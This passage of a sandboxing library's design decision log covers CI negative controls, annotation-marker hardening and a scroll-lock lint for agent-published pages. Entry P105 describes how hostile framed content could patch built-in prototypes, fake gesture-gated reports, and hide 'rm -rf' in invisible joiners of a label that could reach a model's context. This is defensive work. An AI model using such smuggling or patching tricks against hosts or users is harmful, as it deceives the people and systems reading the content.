     act and a beacon, which the browser delivers after the frame is gone: 3 of 3 on each engine.
     Under `sandbox`, Firefox's print dialog held `14.print`'s click until the test timed out: the
     click and each look at the frame are bounded (`recorded`), so it fails by its assertion.
     Under `navigate-guard`, two `files.spec.ts` cases failed by a detached frame ("a page opens
     nothing else" clicked its next button in a page that had gone; the P083 reports case waited
     on the frame's clock): the first checks what reached the server after every click, the
     second waits on the host page's clock. On WebKit, once in four runs, a `live.spec.ts`
     navigation case threw "the display has no frame" while its display restarted: its first
     look (`showLive`) takes a missing frame as a look to repeat.
   - `nonce` fails every test of `strict-csp.spec.ts` (71 by their assertions, 15 by timing out,
     each engine): `others: "fail"`, with `0.opaque-origin` and `0.globals` failing by theirs.
   - `5.blob`, `5.data` and `14.print` are the shipped suite's (`/conformance`): an adopter's run
     of them sees the same, with no change to its API.
4. **CI runs once per commit of a pull request**: ci.yml's `push` is `main` only (was every branch,
   amending P097's `branches: ["**"]`), with `pull_request` and `workflow_dispatch`. A pull
   request's push ran every job twice, the controls with them; a push run can't be re-run by the
   agents, a pull request's can. The release gate reads main's push and dispatch runs, unchanged;
   `test/release.test.ts` pins the triggers. AGENTS.md says how to get CI before a pull request.
5. **After its review, a probe fails for the right reason, named exactly.** (a) A failed `expect`
   counted, a setup check too (`goto` not 200, a positive control): now a probe's deciding
   `expect` carries `probe: ` at the start of its message (`VERDICT`), in the shipped probes
   (`src/conformance`) and the spec tests the registry names, and only a failure whose error
   starts with it counts; the `nonce` control has a probe of its own in `strict-csp.spec.ts` (the
   shell drew and ran the content), since the suite's probes fail there before their verdicts.
   (b) "Fails nothing" was a label: every control that names no test on an engine now says why
   (`holds`), either by a combined control that takes its walls out with another's and fails
   something there (`link-rule,navigate-guard` is new for `link-rule`), or with a reason why no
   probe can see the wall (`self`: an opaque frame's `'self'` matches no origin; `url-origin` on
   WebKit, which keeps no framed cookie); the test checks the cover. (c) Entries named a part of a
   title; now a probe's `[id]`, a served case's id before its colon, or a test's whole title. (d)
   A test declared to fail (`test.fail`) that passes fails the control, unless it is a target.
6. **CI runs the controls in shards.** One engine's 57 controls outlasted a 90-minute job on CI's
   runners (all three cancelled). Each engine now runs four shards, `controls (<engine>, k/4)`,
   60 minutes each (`--shard k/4`: the registry split by each control's measured weight, heaviest
   first to the lightest shard, so `nonce` shares its shard with small ones; stable for a
   registry), each uploading its reports and `verdicts.json`; the `controls` job puts them
   together (`--summary`) and fails if any control failed or never ran on an engine. A job's
   name changed, so release.yml's REQUIRED_CI_JOBS lists the twelve shards and `controls`.
   Later (0.11.0, #46): a shard runs about 42 minutes, but a browser install that usually takes
   20 seconds took 21 (apt mirrors) and the 60-minute shard was cancelled with every control it
   reached passing. A shard now allows 90 minutes, and its install fails on its own past 25.

**Why.** PRINCIPLE 6: a wall never seen to fail proves nothing, and a check that says a wall was
seen to fail when its run never happened is worse than no check. CI's "every control" was 7 of
the 38 there were (57 now, with P094's, P095's, P099's, P100's, P101's and P104's); the rest ran by hand,
when someone remembered, and what DESIGN.md said they fail had drifted from what they do.
**Rejected.**
- Requiring exit 0, or exit 1, alone: either is what a broken run can give.
- Counting any failure of a named test: a browser that can't launch fails every test, and a spec
  whose every test is named (permissions, authorize) would pass a run that never reached Porthole.
- Retrying: a named test that fails only sometimes is not a wall seen to fail; a test that fails
  besides them is either a dependency the registry must name, or a flaky probe to fix.
- Parsing the prose columns of DESIGN.md's tables for each control's probes: the prose explains
  why; the generated table is the exact claim, and the test holds the prose to naming only
  controls that exist.
- Running controls with `kit.spec.ts` until the kit's app applies weakenings: its walls are the
  core's, whose controls run against the leak and served harnesses.
**Threat it re-opens.** None: no default, gate or policy changes; four probes see more.
**Revisit when** Playwright's JSON report changes shape (the judge's tests pin the fields it reads),
a control's run makes a CI job too long (shard the controls across jobs), or the kit's app gains
a weakening seam (then its controls join the registry).

## P105 · 2026-10-20 · After the review of P104: a marker's click within a gesture and the host's view guarded, one clock for follow-ups, text markers beside their line · Accepted; amended by P133; superseded in part by P149 (a marker's click within a gesture)

Amends P104 (its points 1, 3, 5 and 7, and its Trust) and P053's Trust. From the independent
review of P104 and 0.9.0 (botiverse/porthole#37: no P0 or P1, two P2s, six P3s) and from #36
(Ferry, taking 0.9.0: a text marker covered the next word). Measured on Chromium 153, WebKit 26.6
and Firefox 155.

**Decision**, by finding:
1. **P2-2: the selection's re-report is a follow-up too.** After every settled scroll the shell
   sent the person's selection again (`selected`, since P053), whether its box had moved or not,
   outside P104's one-a-second clock. P104's own honest session (140 wheel turns 200 ms apart, a
   mark with a count) in comment mode (text selection on, one selection) sent 120 reports, the
   bridge's 120 a minute, and the marker's click after it was refused (`annotate:rate-limited`):
   the review's R5 on all three engines, and the extended test, failing first with 120 taken
   (Chromium, Firefox). Now the selection is told
   again only when its box moved more than 0.5 px since it was last told (or it changed, or went),
   and on the follow-ups' clock, which both kinds share: at most one report a second together, the
   latest (two in one tick leave the next second empty). The same session now gives 15 `anchored`
   and 15 `selected`, none refused, and the click is taken, on all three. A selection the person
   makes is told at once, as before; only the re-reports wait. A host without counts still hears
   the `anchored` reports 0.8 sent, and its selection again after a scroll only if it moved.
2. **P2-1: the host's view of a mark is the host's to guard, and `activated` needs a gesture.** A
   page can post `activated` for a shown mark on its own `pointerdown`, with the pointer's
   coordinates; the host had it 9 to 121 ms into the press (R4), so a double click asked for on
   the content's own button lands its second click on the bubble's Resolve. THREAT_MODEL §6 asked a
   500 ms guard of confirmations only. Now it asks, of every host: a view that a frame's report
   opens or moves (`activated`, `anchored`, `selected`) takes no press for 500 ms after it appears
   or moves, ignores a press that began before that, opens beside the frame rather than over the
   report's box where the layout allows, takes no focus, and puts no destructive action one click
   away. ADOPTING.md § Annotations has the guard (`guardPresses`), P104's Trust says so.
   The narrowing, which holds: `createHost` takes `activated` only while `surface.userActivation()`
   isn't false (the gesture gate's reading: undefined, where a platform can't tell, passes; a
   throw drops it). A real marker click gives the host's page transient activation on all three
   engines, though the shell cancels the press (activation comes before the event is dispatched);
   a page's own post at load or on a timer has none (measured: a sandboxed frame's timer posts
   arrive with the host inactive; a click in it, its `mousedown` cancelled, activates the host).
   Playwright's `evaluate` is itself a gesture and activation lasts 5 s on all three, so the test
   asks nothing of either page for 7.5 s first. It stops a view opened with no gesture at all, and
   no more: activation lasts 5 s after any gesture anywhere on the page (a click on the host's own
   UI, typing in the content, the click that opened the display), and a fake posted then, on a
   timer or a scroll, is taken (point 9); one on the person's own press is R4. The host's duty
   above is the defence. A custom
   platform's `userActivation()` (already required) that answers false drops every marker click,
   as it refuses every gesture-gated call.
3. **#36: a text marker beside its line, not over the next word.** P104 drew it at the words' end,
   raised (left at their right + 2, top 12 px above the line): its lower 6 px lay over the next
   word's first letters, and on a narrow page, when the words ended at a wrapped line's start,
   between two lines. Now it is centred on the anchor's last line, at the first of these places
   that is inside the frame, clear of that line's words, and over nothing of the content's but a
   box holding the anchor, with nothing else between the words and it (the shell hit-tests the
   place with `elementsFromPoint`, its own layer aside): the line's gutter, just past the right
   edge of the anchor's block (its content box); where the frame is too narrow for that, the
   frame's right edge; where something else is beside the block (a table's next cell, a card in a
   row), just past the line's last word. Markers ending on one line of one block go together, in
   the order their words end. Where the bubble with its glyph fits in none of these, its number
   alone does (compact: 18 px for one digit, inside a phone page's 20 px padding); where that fits
   nowhere either, the group goes as far right as nothing else stands in the way, over the line's
   end. The pointer on a marker lights its words as the active mark's are. A draw now measures
   every marker before it changes a node, and leaves each marker that stays where it is in the
   layer: one taken out and put back mid-press lost its click on WebKit (seen once the pointer's
   arrival lit a mark and redrew). Element markers are placed as they were.
   Judged on screen (16 px text, line height 1.6; a centred 640 px column, and a 390 px page with
   full-width text and 20 px padding; anchors ending mid-line, at a line's end, at a wrapped line's
   start, two and three on one line, in a card, in a table cell, and elements; Chromium, Firefox,
   WebKit): on the column, no marker covers a glyph (0.9.0's touched 14 words); on the phone none
   does but where two or three anchors end on one full line, which covers that line's last letters
   (0.9.0's touched 13 words there, and sat between lines). The gutter is worse than 0.9.0's place
   in one way: a marker for words that end mid-line, or on a short line, sits up to the column's
   width from them, tied to them by the line, its order and their highlight (and, with a pointer,
   by the light on hover). Taken for the column it gives: which lines have comments reads at a
   glance, and a marker doesn't move as the line's words reflow.
4. **P3-1: the shell's guarantees say what they hold against.** The shell shares the content's
   realm and, at a marker's press, called the live prototypes: content that replaced
   `Event.prototype.stopImmediatePropagation` heard a real press (R1), one that redefined the
   `MouseEvent.prototype.clientX` getter made the shell miss the click (R2), and one that wrapped
   `Element.prototype.matches` got the closed shadow root from the shell's insertion guards and
   rewrote a marker (R3), on all three engines. Restated in THREAT_MODEL §7, P104's Trust, P053's
   Trust, DESIGN.md and the shell's comments: a press is unheard and can't be cancelled, and the
   layer is out of reach, against content that patches none of the built-ins (CHANGELOG 0.9.0's
   wording is the release's). The narrowing, small and a reading of the same functions: the
   marker's listener reads and stops a press through the platform's own functions and getters,
   kept before content runs, as the navigation guard does (`stopImmediatePropagation`;
   `preventDefault` as kept before a tab's shell locks its own; `target`, `type`, `button`,
   `clientX`, `clientY`; DOMRect's sides; `Reflect.apply`), and `tell` reads `window.parent` once
   (it is `[Replaceable]`). R1 and R2 no longer work (test and control `marker-originals`). R3
   still does, and picking's listeners still read the live prototypes. Nothing in the layer is
   secret.
5. **P3-2: controls for what had none.** `marker-prevent` (the press's `preventDefault` out: focus
   moves, on every engine). Its selection probe was blind: a click on a marker never changes a
   selection, with or without the cancel, since markers aren't selectable. So it now also drags
   from the marker over the next line's words, which WebKit then selects; Chromium and Firefox
   don't, either way (measured). `follow-throttle` (`FOLLOW_EVERY` 0: the honest session's count,
   now a `probe:` verdict); `follow-count`, with a test of its own (marks without counts, a scroll:
   nothing after the settle); `selection-follow` (0.9.0's re-report after every settle). DESIGN.md
   said `marker-click` covered focus and selection: it covers the handlers, `marker-prevent` focus
   and the selection.
6. **P3-3: a platform's `viewport()` that answers no size or throws** raised a TypeError out of the
   transport's listener (the report was dropped: closed, but out of the listener). Now
   `createHost` reads it in a `try` and takes only numbers, and `clampRect` takes null as unknown:
   every box is nothing at the frame's corner, and nothing throws.
7. **P3-5: labels lose what the person can't see.** P104 named a wordless element by its `alt`,
   `aria-label` or `title`, text the person never sees on the page, which could carry bidi
   controls or zero-width characters into the host's UI, or a model's context through a host
   that forwards it. `parseAnchor` (so `parseReport` and `checkMarks`) takes out of every label
   every character P100's rule names, with none of its exceptions (point 9), now one definition in
   `src/bridge/unseen.ts`. Selectors keep theirs, to be found again; THREAT_MODEL says a quote
   handed to a model is the page's words.
8. **P3-4 and P3-6: written down.** The frame's size is read for each report the host takes,
   before its rate: one forced layout of the host's page per message, which a repeated
   `ui/initialize` already causes (accepted; the clamp after the gate would sit in the bridge's
   delivery). A box is in the frame's own CSS px: a host that scales or transforms the frame maps
   it through that transform (THREAT_MODEL §7, ADOPTING.md, `AnnotationRect`).

9. **After the review of 3969ebc** (no P0 or P1; R5, R1 and R2 hold, every control fails exactly
   its probes):
   - **P2-A: the guard in ADOPTING.md let presses through.** It caught `click` alone, and let one
     with `detail` 0 pass: a menu item that clicks itself when a press that began elsewhere ends
     on it (Radix's pattern; Base UI's items click on `mouseup`), and a trigger that acts on
     `pointerdown`, fired within 500 ms (the review's R9). Now the guard makes the view `inert`
     (and `pointer-events: none`) while it arms, so nothing in it takes a press, a click or focus, and
     after that it drops the end of a press that didn't begin on it (`pointerup`, `mouseup`,
     `touchend`, `click`) until one does, or a key. Portaled menus and popovers are outside the
     view: they go in a container inside it, or are guarded too, and close when it moves. §6 says
     a press of any kind. A leak test runs the snippet as ADOPTING.md has it (the review's three
     cases, a press held past the arming, then a press and a key that are taken); the old snippet
     fails it by the menu item's release.
   - **P2-B: a tap on a marker was never reported on WebKit** (since 0.9.0): WebKit made no click
     of a tap on the marker, whose only listener was the window's, though it did for a button.
     Each marker now has a click listener of its own, which never runs (the window's first
     listener stops every click on the layer): WebKit then clicks. A tap reports on all three
     engines, with a touch screen and in a phone's emulation (iPhone 13 on WebKit, Pixel 5 on
     Chromium; Firefox has none), after 6 s of nothing: the tap's own activation is what the host
     takes it by (measured: the host's page is active when the report arrives). The reference
     host's page now has a viewport meta, as a phone's page has: without it the emulation lays the
     page out 980 px wide at 0.4, and Playwright's taps land beside the frame. Control `marker-tap`
     (the listener out) fails the test on WebKit; Chromium and Firefox click a tap without it.
   - **P3-A: the label strip wasn't closed.** It kept P100's exceptions (the parts of emoji, a
     joiner between two shaped letters), and a Mongolian variation selector, itself a mark of a
     shaping script and default-ignorable, made a joiner beside it look shaped, then was taken out
     itself: a 107-character label kept 48 joiners, `rm -rf` in bits. Now every code point the rule
     names goes, no exceptions: an emoji in a label loses its joiners and selectors (its faces
     stay). Tested with that label, and 20,000 random ones from the review's pool, none of which
     leaves anything `unseen` refuses.
   - **P3-B:** THREAT_MODEL and point 2 said a page could no longer open the host's view at load, on
     a timer or on a scroll; within 5 s of any gesture anywhere on the page it can (the review's
     R7b). Both now say so, and that the guard is the defence.
   - **P3-C: placing markers after a change of the content was dear** (the longest task, 300
     paragraphs with counts: 44, 53 and 19 ms on Chromium, WebKit and Firefox; 200 marks in one
     3,000-line `<pre>`: 168, 163 and 102 ms). A line's end was read from the whole rest of its
     block, for each marker; each hit test walked every mark and marker the last draw left in the
     layer (0.13 ms a test, measured); a mark's block was found again on every change. Now the
     line's end is read 64 characters at a time, only until the text leaves the line; the layer's
     marks and markers are out of the hit tests while places are tested (hidden in one task, never
     taken out of the page); a marker whose line is out of view is placed without a measure or a
     test; a block is kept while it still holds the words. Measured again: 18, 22 and 16 ms; 24,
     48 and 40 ms (without counts: 5, 6 and 11; 13, 25 and 37). THREAT_MODEL and DESIGN say what it
     costs and that it is bounded.
   - **P3-D: nothing pinned #36.** A leak test now reads every word's glyph boxes against the points
     the layer takes (a 2 px grid) on the column page, all of its cases, and on the phone page's
     lines with one marker each: no marker covers a word, on all three engines. Control
     `marker-place` (the marker just past its words, centred on the line, as 0.9.0 placed it
     across) fails it. The press test's drag goes round the paragraph, so it holds wherever the
     marker is.
   - **P3-E:** CHANGELOG.md's Unreleased section says what a host sees change, what to act on first.
   - **CI's WebKit (PR #38):** `selection-follow` and `follow-throttle` failed nothing there: the
     honest session's verdict was a count of follow-ups over 140 wheel turns, and a slower runner
     settles fewer of them, so a shell without the clock stayed under it. The test now also
     scrolls eight times 300 ms apart from inside the frame, each a settle on any machine, and the
     host page notes when each follow-up arrives: the selection's re-reports, and the marks'
     follow-ups, must each come at least 700 ms apart (the clock keeps them 1 s apart; without it
     they come 300 ms apart). Both controls fail it on WebKit pinned to one CPU. That run also
     showed P104's settle test counting the script's steps, 30 ms apart, while a starved
     engine's scroll events bunched across a late frame: it counts the events now.
   - **P3-F:** THREAT_MODEL had P105 in §8 as merged and its status line naming it. As P104's own
     change did, it now describes what P105 does where it does it, without a §8 row; the release
     commit says what the document describes.

**API.** No signature changes. What a host may see change: `activated` is dropped while its page
has no transient activation; the exported `parseAnchor` returns a label without invisible
characters; `selected` comes again after a scroll only when its box moved, on the follow-ups'
clock; text markers are elsewhere (`activated`'s box is the marker's, wherever it is drawn); a
tap on a marker is reported on WebKit; ADOPTING.md's `guardPresses` takes `...parts` and returns
`{ placed }` as before.

**Tested.** `test/annotate.test.ts`, on `createHost` over a stand-in platform: `activated` dropped
where `userActivation()` answers false or throws, taken where it answers true or undefined; a
`viewport()` answering null, a string, sizes as strings, throwing, or with a throwing getter: every
box nothing at the corner, nothing thrown out of the listener; `clampRect(rect, null)`; a label's
bidi override, zero-width, tag, soft hyphen and control characters taken out, emoji and a Persian
joiner kept, a quote's soft hyphen kept, the host's own marks checked the same way.
`leak/annotate.spec.ts`, on Chromium, WebKit and Firefox: the honest session in comment mode (its
follow-ups, the selection's too, at most 45 in 28 s, nothing refused, the click after it taken;
failed first with 120 on Chromium and Firefox); marks without counts told nothing after a scroll; a
drag from a marker leaves the selection as it was; a page that patches
`Event.prototype.stopImmediatePropagation` and `MouseEvent`'s `clientX` and `clientY` neither hears
a marker's press nor stops its report; a page's `activated` posted 6.5 s after the marks arrived,
with no gesture, not taken, and one on the person's own press in the content taken (the duty's
case); the marker helpers find a marker where it is, by the points along its line where the layer
takes the pointer. Negative controls, each alone, failing exactly their test on all three engines:
`marker-prevent`, `marker-originals`, `follow-throttle`, `selection-follow`, `follow-count`,
`annotation-activated-gesture`; and `marker-click` (now also failing the patched-prototypes case),
`marker-trusted`, `annotation-activated`, `annotation-activated-count`, `annotation-checks` and
`annotation-rect-clamp` again, as before.

**Tested, after the review of 3969ebc.** Unit: the review's label and the 20,000 random ones.
Leak, on all three engines: the tap test (touch screen, iPhone 13, Pixel 5), the placement test,
the guard test. Controls `marker-tap` and `marker-place`, and every control P105 added or touched,
again.

**Threat it re-opens.** None: each point narrows what content can do or says what holds; no
default, gate or policy loosens.

**Rejected.**
- A budget of its own for `activated` (the review's other way for point 1): one clock keeps an
  honest page's follow-ups at half the shared rate, which leaves a click its room, without a second
  rate in the bridge (P104's reason). Two clocks, one a kind, would together be 120 a minute, the
  whole budget, on a session longer than a minute.
- A token in each marker's report, so a host takes only the shell's: the content shares the
  shell's realm and would read it.
- The marker at the line's last word everywhere: it covers nothing on the column either, but its
  place moves with each line's length and each reflow. It is the place in a cell or a card, where
  the gutter is someone else's.
- #36's other way, a dot without a number by the words and the number on hover: there is no hover
  on a phone, and the number is what P104 is for. Compact keeps it.
- Capturing `matches` and `querySelectorAll` for the insertion guards (R3): they run on every node
  the page inserts, through three prototypes; done right that is a change of its own to the
  shell's guards, for nothing secret.
- Refusing a label with an invisible character, as P100 refuses an update: a label is only shown,
  and a selection with a soft hyphen is ordinary.

**Revisit when** a layout puts text beside a block that hit testing can't see (`pointer-events:
none`), a host shows right-to-left text (the gutter is on the right), a host needs to place
markers itself (then it draws them from `anchored`), an engine changes what gives a page
activation, or MCP Apps defines annotations.

## P106 · 2026-10-23 · A page held to one screen by its own styles is warned before it is published · Accepted; amended by P110

From Raft's triage of its Artifacts (task #71): agents' first versions of high-fidelity mockups,
bundled from an app's own code, carry the app shell's global styles, `html, body { height: 100%;
overflow: hidden }` and `#root { position: fixed; height: 100dvh; overflow: hidden }`, right for
the app and wrong for a long page in a frame: it doesn't scroll. 2 of 50 artifacts on the server
had it (the first version broken, the second fixing it by overriding the styles); one also had an
inner box take the wheel. Nothing told the agent: the manual spoke only of sideways overflow, and
`admitFiles` didn't look.

**Decision.**
1. **`scroll-lock`, a warning** in `lintContent` (so `admitContent`) and `lintFiles` (so
   `admitFiles`), from `src/check/scroll.ts`: a cascade, read from the text, of the few
   properties that matter (overflow, height, max-height, position, top and bottom, with their
   shorthands) over the three elements that hold a document: html, body, and the body's one
   element of content (the root: `#root`, `#app`, a lone `div`; none where body has two). It
   warns where one of them holds the page and nothing below body scrolls itself:
   - html with overflow-y hidden or clip;
   - body with overflow-y hidden or clip, where html's overflow is visible or body is one screen;
   - the root with overflow-y hidden or clip, one screen tall;
   - any of them `position: fixed`, one screen tall.
   Nothing below body scrolls itself: no element in the page's own markup below body has
   `overflow` or `overflow-y` auto or scroll, by its `style=""`, by a Tailwind class (where
   Tailwind is loaded), or by a rule the check reads whose selector matches it (with the selectors
   the check can match; one it can't read, or that matches nothing in the markup, doesn't count).
   The root itself isn't such an element, by its `style=""`, its classes or a rule: it is in the
   cascade, so its own values decide. One screen tall with overflow-y auto or scroll, it scrolls
   the page (no warning); without a height it grows with what it holds and has nothing to scroll,
   so `html, body { height: 100%; overflow: hidden } #root { overflow-y: auto }`, or the same
   with `<div id="root" style="overflow: auto">`, is held. A root that scrolls in a height the
   check can't read is its own box, as an inner one is (no warning): under a flex or grid body
   (its `display`, or Tailwind's `flex`, `grid`; the root's height is the layout's: `flex-1`), or
   with a height of another shape (a length, `min()`, `var()`, a `calc()` other than below, an
   arbitrary `h-[…]`), where body itself is one screen tall. It is held where its height is the
   content's (unset, `auto`, `fit-content`, or 100% of a body that is) under a block body, and
   wherever body isn't one screen tall (a body that grows with the page holds a flex column that
   does too: `html { height: 100%; overflow: hidden } body { display: flex; flex-direction:
   column; overflow: hidden } #root { overflow: auto }` is held).
   Where one does, the page may scroll in that box (a dashboard's `main { flex: 1; overflow-y:
   auto }`), and the text can't tell which box holds the content: no warning; the manual's line on
   the wheel says the rest. Matched against at most 2,000 elements, 32 deep, 256 selectors and a
   million steps (each selector's compound and element tried once).
   **A page its script draws** (body holds at most one element of content, with no text, and the
   page has a script: `<div id="root"></div>`) has nothing to match: it is warned, but said as a
   page that looks held: "The page looks held to one screen in its frame: … If it is meant to fit
   one screen, or a box its script draws scrolls the content, ignore this; otherwise let it scroll
   as a document: …". A page with its content in the markup is told "The page won't scroll in its
   frame: … Unless it is meant to fit one screen, let it scroll as a document: …".
   One screen: height or max-height (or `block-size`, `max-block-size`) `100vh` (`dvh`, `svh`,
   `lvh`) or `calc(100vh - 4rem)` (the whole less one positive length: px, rem, em, %, vh),
   `100%` or `calc(100% - 56px)` of a one-screen parent (html's 100% is
   the frame's; Tailwind's arbitrary `h-[calc(100vh-4rem)]` read as Tailwind writes it, with
   spaces around `-` and `+`) or of the frame where it is fixed or absolute, or fixed or absolute with both top
   and bottom set (`inset: 0`). Measured with Playwright's Chromium and Firefox (a 3,000 px
   page, a 400 px frame, the wheel): each of these stops it; `body { overflow: hidden }` alone
   does (the viewport takes body's overflow), as does `#root { position: fixed; inset: 0 }`
   without any overflow; `#root { overflow: hidden }` without a height, `#root { height: 100% }`
   under a body as tall as its content, `html, body { height: 100% }` alone, and
   `overflow-x: hidden` alone don't; a one-screen `#root { overflow: auto }` under a held body
   scrolls in the root. WebKit couldn't run on the box; nothing here is engine-specific CSS.
   Why the markup: an app's whole stylesheet, bundled into a page, has scroll boxes of its own (a
   list, a sidebar) that a page may never draw; counting every such rule would leave the app
   shell's page, the case this is for, unwarned.
2. **What it reads:** `<style>` and `<link rel=stylesheet>` in document order (not for print, not
   alternate), the linked sheets found in the version and their `@import`s, `style=""` on the
   three, rules whose selectors it can match (type, id, class, `*`, `:root`, `:only-child`,
   `:first-child`, descendant and child), and, where the page loads Tailwind (its CDN, or a
   Tailwind stylesheet), the utilities that hold a page (`h-screen`, `h-full`, `overflow-hidden`,
   `fixed`, `inset-0`…). Specificity, order, `!important` and cascade layers pick each value, so
   a later override, as the triage's second versions wrote, is seen. A layer's place is where it is
   first declared or its block opens, a sub-layer's rules below its parent's own, unlayered rules
   above all layers, reversed for `!important`; each value is picked once every sheet is read.
   **Bounded:** a page's stylesheets are each read once (a sheet linked or imported again is read
   where it first comes), at most 32 of them and 4 MiB in all, its own `<style>` elements
   included; past that, the rest isn't read (a later one that fits still is). Each
   is asked of the caller once per place it is named from. The check is then linear in what it
   reads: ten sheets each importing the next six times read ten sheets, not 6^10; each element
   keeps, per longhand, only each layer's winner so far (within a layer, and within `!important`
   or `style=""`, specificity and order decide; the layers' order picks among those once all is
   read), and the layers' tree is built in place, so a sheet of 80,000 declarations, or an `@layer`
   of 80,000 names, costs what sixteen of 5,000 do. A rule's selectors are read one at a time, and
   a scroll rule's kept only while there is room for them (a 2 MiB rule of 300,000 selectors ran
   out of memory at 128 MB before). An element's classes are a set, and a compound
   selector of more than 32 ids and classes matches nothing, so matching a compound against an
   element is bounded work, for html, body and the root as for the elements below body: the size
   of the sheets and the size of the page add, not multiply. A layer named more than 16 deep
   (`a.b.c…`, with the layers it is in) isn't read: its rules are dropped, but its first 16 parts
   are declared where it comes, as a browser declares them, so the layers' order holds. A page's
   sheets name at most 1,024 layers (each, parents included): a new one past them isn't declared
   and its rules aren't read, as a layer too deep (each layer kept every value its rules gave:
   2 MiB of anonymous layers needed 128 MB of heap, of layers 15 parts deep 256 MB, in 8daa075
   too). A layer's name with the layers it is in (`a.b.c`) is at most 256 characters: a longer
   one isn't declared, nor its rules or the layers in it read (each anonymous layer in a 1.9 MB
   one copied its name: out of memory at 1,024 MB; in a 1 MB one, past 300 s).
   **A version's pages** (`lintFiles`, so `admitFiles` at publish): the rule reads the pages an
   agent opens first, the entry and then the others in path order, at most 8 in all, each as a
   page alone (its sheets read as it streams them: nothing parsed is kept from one page to the
   next). Only the pages' paths are kept for it, and the eight it checks are decoded again there
   (keeping every page's text took 96 MB for 500 pages of 192 KB). The 8 share one budget: 8 MiB of stylesheet read, every sheet each page reads (one two
   pages link is read for each) and each page's own `<style>`, and two million steps of matching
   scroll rules against markup. A page that would spend more than is left isn't checked, nor are
   any after it, the cheap ones too. Where pages aren't checked (past 8, or past the budget), one
   warning says how many: "N pages not checked for scroll lock: the check reads the entry and at
   most 7 other pages, within one budget. If one of them holds html, body or its root to one
   screen (…), let it scroll as a document." A page over its size isn't read at all (its error
   says so) and isn't counted. A warning, so an unchecked page is a warning missed, never a
   refusal. Bounded: whatever a version holds, the rule reads at most 8 pages and 8 MiB of
   sheets (the review's 500 pages sharing a 250 KB sheet took 13.8 s; 999 pages sharing a 1 MB one
   now read 8). Why not read each sheet once for the version and replay it for each page (the
   fourth review's answer): its parsed rules took about 100 bytes a byte, kept for the version (a
   page with one 2 MiB sheet ran out of memory at 128 MB; eight with their own took 1.5 GB), for
   an advisory rule whose pages that matter are the ones an agent opens.
3. **The warning says what to do:** what holds it, as the page wrote it, and the rule that undoes
   it under the page's own selectors (so it wins by coming later; `!important` where the hold
   was). The page's CSS goes into the agent's context, so only values of a known shape are echoed
   (lengths, percentages, viewport units, 0, auto, hidden, clip, fixed, static…; else the property
   and `…`), each declaration (its `!important` included) and selector at most 60 characters, and
   a selector with escapes, other than plain characters or longer is given as the element's own
   name: `#root` where the root's id is plain and `#id` at most 60 characters (the id is page text
   too), else `body > div`, or `body > *` for an element HTML doesn't have (a custom element's
   name is page text too). Where that name has less specificity than the selector it stands for
   (`body > div` for a 61-character `#id`, `#root` for `body > #\72 oot.x`), the fix is
   `!important`, or it couldn't win. So: `add html, body, #root { height: auto; overflow: visible; position: static } after
   those rules`, `take h-screen overflow-hidden off body's class`, or `take … out of html's style
   attribute`. In `lintFiles` it names the stylesheet and line the hold is in; a page's own
   `<style>` is reported once.
4. **The manual** (the Pages section, every kind): "It scrolls as a document: unless it's meant to
   fit one screen (a game, a canvas), don't hold html, body or the element that holds it all to one
   screen (height: 100% or 100vh with overflow: hidden, or
   position: fixed), or what's below the first screen can't be reached. A box that scrolls by
   itself takes the wheel while the pointer is over it: keep those to parts of the page (a wide
   table, a long list), never the whole of it."

**Why.** The agent learns it at publish, with the fix in the words of its own CSS, instead of from
a person who can't scroll. A warning and not a refusal: some pages are one-screen apps on purpose,
and a text read can't be sure.

**Rejected.**
- Overflow hidden on html or body only together with a one-screen height (the triage's first
  rule): body's overflow alone stops the viewport, measured above; requiring the height misses
  `body { overflow: hidden }`, which is the common way to stop a page's scroll.
- Measuring it in a browser (`checkPage` comparing the document's scroll height with the frame):
  publish has no browser; a later check may add it, and then the wheel too.
- Warning on an inner one-screen scroll box: it does scroll, and an app's sidebar is one; the
  manual says it instead.
- Warning where a box below body scrolls, unless it is shown to hold the page: from the text, a
  box's height in a flex or grid layout can't be told, and the review's three cases (a flex
  `main`, Tailwind's dashboard, a `style="overflow: auto"`) were false warnings.
- Any rule that gives something below body a scroll box silencing the warning (the first answer
  to that review): an app's bundled stylesheet always has one, and its pages went unwarned.

**Limits.** Not read: rules under `@media` (but `all` and `screen`), `@supports`, `@container`;
`:is()`, `:where()`, `:not()`, attributes and sibling combinators (they match nothing); nested
rules; values through `var()` or `calc()`; `@import … layer()` beyond a name; a layer named more
than 16 deep; a sheet's second link or import; what scripts set; stylesheets from another origin;
sheets past the budget. Each can miss a hold or an override (a warning then wrong, never
a refusal). A body with stray unclosed tags may be taken as having one child. A root that scrolls
under a flex or grid body, or with a height the check can't read, is taken as its own scroll box:
where it is in fact as tall as its content (a flex column's item without `flex: 1`, a `min()`
that comes to its content), the hold is missed. In a version, pages past the entry and 7 more,
or past the budget (8 MiB of sheets, two million match steps), aren't checked: a warning says
how many. A page's layers past 1,024, and a layer's name past 256 characters, aren't read: that
misses a hold in them, and it can warn wrongly too, where the hold is in a layer read and what
undoes it is in one that isn't (`html { overflow: hidden }` in layer `p0`, and `html { overflow:
visible }` in a new layer past the cap). Known, to follow: the app shell's fix names
only html (`add html { … }`), and body's overflow, which the viewport takes once html's is
visible, is said by a second warning after it; an `!important` hold inside a layer can't be
undone by the unlayered `!important` the fix suggests (a layer's `!important` beats it), so the
same advice comes again; `display: -webkit-box` isn't taken as flex.

**Tested.** `test/check.test.ts` (a page held to one screen): the app shell's exact styles (the
message and line), body or html hidden alone, the root by height, max-height and `inset: 0`, a
lone `div` by `:only-child`, `style=""`, `!important`, a more specific hold over a later override,
Tailwind's CDN utilities on body and a build's class rules; none for overflow hidden on the root
without a height, a one-screen height without overflow hidden, `overflow-x: hidden`, an inner
element, two body children, a one-screen scroll box in a held body, 100% of a content-tall body;
later overrides (same `<style>`, a later one, `style=""`, unlayered over layered, a comment),
part of an override not enough; the limits (`@media`, `@supports`, `var()`, `:is()`); the
manual's line in the artifact, fill and inline manuals; after review: none where something below
body scrolls in the markup (a flex `main`, Tailwind's dashboard, `style="overflow: auto"`), held
where it only scrolls sideways; an app bundle (the shell's styles and `.message-list { overflow-y:
auto }`, an empty `#root`) warned in the hedged words, silent with a `.message-list` in its markup
(also through `#root > section .message-list`), held where the markup has no match, the selector
can't be read (`:hover`) or doesn't match (`section > .message-list`); the shell's styles over
content in the markup said flatly; a hostile `top:` value and a long one not echoed, an escaped
selector given as `#root`; after the second review: a scroll rule on the root without a height
held (`#root { overflow-y: auto }`, `body > div { overflow: auto }`), one screen tall not, a box in
the root or one of two in body still a scroll box; a plain id of 1,400 characters given as `body >
